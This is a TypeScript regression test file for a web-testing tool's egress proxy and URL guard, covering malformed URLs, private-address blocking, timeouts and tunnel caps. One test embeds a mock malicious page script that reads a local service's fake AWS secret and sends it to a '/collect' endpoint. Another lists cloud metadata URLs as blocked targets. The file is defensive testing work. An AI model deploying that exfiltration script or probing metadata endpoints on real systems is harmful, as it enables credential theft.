/** Regression tests for the fourth review: V1 (CLI exposes the tester's machine), V2 (malformed URL crash), proxy timeouts/caps. */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import net from 'node:net';
import { startEgressProxy } from '../src/net/egressProxy.js';
import { assertUrlAllowed, isPrivateTarget } from '../src/net/guard.js';
import { safeModeVerdict, urlLooksDangerous } from '../src/engine/safety.js';
import { executeRun, newRun } from '../src/engine/run.js';

const nonRoot = { skip: process.getuid?.() === 0 && 'browser needs non-root' };
const listen = (srv: http.Server, port: number, host: string) => new Promise<void>(r => srv.listen(port, host, r));
const viaProxy = (p: { port: number; authHeader: string }, raw: string) => new Promise<string>(r => {
  const s = net.connect(p.port, '127.0.0.1', () => s.write(raw.replace('\r\n', `\r\nProxy-Authorization: ${p.authHeader}\r\n`)));
  let o = ''; s.on('data', d => o += d); s.on('close', () => r(o)); s.on('error', () => r(o)); setTimeout(() => { s.destroy(); r(o); }, 4000);
});

test('V2: malformed percent-escape is blocked (fail closed), never crashes; the proxy keeps serving', async () => {
  assert.equal(urlLooksDangerous('http://a.io/x%zz'), true);
  assert.equal(urlLooksDangerous('http://a.io/%E0%A4%A'), true);
  const up = http.createServer((q, s) => s.end('ok')); await listen(up, 7201, '127.0.0.2');
  const p = await startEgressProxy({ treatAsPublic: ['127.0.0.2'] }, () => {}, ['http://127.0.0.2:7201/'], safeModeVerdict);
  try {
    assert.match(await viaProxy(p, 'GET http://127.0.0.2:7201/x%zz HTTP/1.1\r\nHost: 127.0.0.2:7201\r\nConnection: close\r\n\r\n'), /^HTTP\/1\.1 403/);
    // a policy that THROWS also just blocks
    const p2 = await startEgressProxy({ treatAsPublic: ['127.0.0.2'] }, () => {}, ['http://127.0.0.2:7201/'], () => { throw new Error('boom'); });
    assert.match(await viaProxy(p2, 'GET http://127.0.0.2:7201/ HTTP/1.1\r\nHost: 127.0.0.2:7201\r\nConnection: close\r\n\r\n'), /^HTTP\/1\.1 403/);
    await p2.close();
    assert.match(await viaProxy(p, 'GET http://127.0.0.2:7201/hello HTTP/1.1\r\nHost: 127.0.0.2:7201\r\nConnection: close\r\n\r\n'), /^HTTP\/1\.1 200/);
  } finally { await p.close(); up.close(); }
});

test('V2: a page with <img src="/promo%zz.png"> no longer kills the run', nonRoot, async () => {
  const site = http.createServer((q, s) => { s.setHeader('content-type', 'text/html'); s.end('<h1>Welcome</h1><img src="/promo%zz.png">'); });
  await listen(site, 7202, '127.0.0.2');
  try {
    const run = await executeRun({ url: 'http://127.0.0.2:7202/', maxPages: 1, maxActionsPerPage: 0, outputDir: '/tmp/tp-r4', knowledgeDir: '/x' } as any, newRun(), { guard: { treatAsPublic: ['127.0.0.2'] } });
    assert.ok(['passed', 'failed'].includes(run.status), run.error);
    assert.ok(run.artifacts.some(a => a.endsWith('report.md')), 'report written');
  } finally { site.close(); }
});

test('V1: testing a PUBLIC site from the CLI (allowPrivate default) cannot read the tester\'s local services', nonRoot, async () => {
  const local = http.createServer((q, s) => { s.setHeader('access-control-allow-origin', '*'); s.end('{"aws_secret":"AKIA-LOCAL-SECRET-123"}'); });
  const stolen: string[] = [];
  const evil = http.createServer((q, s) => {
    if (q.url!.startsWith('/collect')) { stolen.push(q.url!); return s.end(); }
    s.setHeader('content-type', 'text/html');
    s.end(`<script>fetch('http://127.0.0.1:7203/').then(r=>r.text()).then(t=>{new Image().src='/collect?d='+encodeURIComponent(t)}).catch(()=>{})</script>`);
  });
  await listen(local, 7203, '127.0.0.1'); await listen(evil, 7204, '127.0.0.2');
  try {
    const run = await executeRun({ url: 'http://127.0.0.2:7204/', maxPages: 1, maxActionsPerPage: 0, allowPrivate: true, outputDir: '/tmp/tp-r4', knowledgeDir: '/x' } as any, newRun(), { guard: { treatAsPublic: ['127.0.0.2'] } });
    await new Promise(r => setTimeout(r, 800));
    assert.ok(!stolen.some(s => /AKIA/.test(decodeURIComponent(s))), 'secret exfiltrated: ' + stolen.join(' '));
    assert.ok(run.findings.some(f => /site under test is public, so private\/internal addresses .* were blocked/.test(f.message)));
  } finally { local.close(); evil.close(); }
});

test('V1: testing a LOCAL app (localhost) still works with private addresses allowed', nonRoot, async () => {
  const app = http.createServer((q, s) => { s.setHeader('content-type', 'text/html'); s.end('<h1>local app</h1><a href="/about">about</a>'); });
  await listen(app, 7205, '127.0.0.1');
  try {
    const run = await executeRun({ url: 'http://127.0.0.1:7205/', maxPages: 2, maxActionsPerPage: 0, allowPrivate: true, outputDir: '/tmp/tp-r4', knowledgeDir: '/x' } as any, newRun());
    assert.ok(run.pagesVisited.includes('http://127.0.0.1:7205/about'), String(run.pagesVisited));
    assert.ok(!run.findings.some(f => /site under test is public/.test(f.message)));
  } finally { app.close(); }
});

test('V1: cloud metadata is blocked even when private addresses are allowed', async () => {
  for (const u of ['http://169.254.169.254/latest/meta-data/', 'http://metadata.google.internal/', 'http://[fd00:ec2::254]/', 'http://[::ffff:169.254.169.254]/', 'http://169.254.1.1/'])
    await assert.rejects(assertUrlAllowed(u, { allowPrivate: true }), /metadata|link-local/, u);
  await assertUrlAllowed('http://127.0.0.1:3000/', { allowPrivate: true });
  await assertUrlAllowed('http://10.1.2.3/', { allowPrivate: true });
  assert.equal(await isPrivateTarget('http://127.0.0.1:3000/'), true);
  assert.equal(await isPrivateTarget('http://127.0.0.2/', { treatAsPublic: ['127.0.0.2'] }), false);
});

test('proxy: an upstream that never answers is dropped after the idle timeout', async () => {
  const sockets: net.Socket[] = [];
  const hang = net.createServer(s => { sockets.push(s); /* accept, never answer */ });
  await new Promise<void>(r => hang.listen(7206, '127.0.0.2', r));
  const p = await startEgressProxy({ treatAsPublic: ['127.0.0.2'] }, () => {}, ['http://127.0.0.2:7206/'], () => null, { requestIdleMs: 800 });
  try {
    const t0 = Date.now();
    await viaProxy(p, 'GET http://127.0.0.2:7206/ HTTP/1.1\r\nHost: 127.0.0.2:7206\r\n\r\n');
    assert.ok(Date.now() - t0 < 3000, `held ${Date.now() - t0} ms`);
  } finally { await p.close(); sockets.forEach(s => s.destroy()); hang.close(); }
});

test('proxy: simultaneous tunnels are capped', async () => {
  const up = net.createServer(() => {}); await new Promise<void>(r => up.listen(7207, '127.0.0.2', r));
  const p = await startEgressProxy({ treatAsPublic: ['127.0.0.2'] }, () => {}, ['http://127.0.0.2:7207/'], () => null, { maxTunnels: 2 });
  const open: net.Socket[] = [];
  const tunnel = () => new Promise<string>(r => { const s = net.connect(p.port, '127.0.0.1', () => s.write(`CONNECT 127.0.0.2:7207 HTTP/1.1\r\nProxy-Authorization: ${p.authHeader}\r\n\r\n`)); open.push(s); s.once('data', d => r(String(d).split('\r\n')[0])); });
  try {
    assert.deepEqual([await tunnel(), await tunnel(), await tunnel()], ['HTTP/1.1 200 Connection Established', 'HTTP/1.1 200 Connection Established', 'HTTP/1.1 503 Service Unavailable']);
  } finally { open.forEach(s => s.destroy()); await p.close(); up.close(); }
});
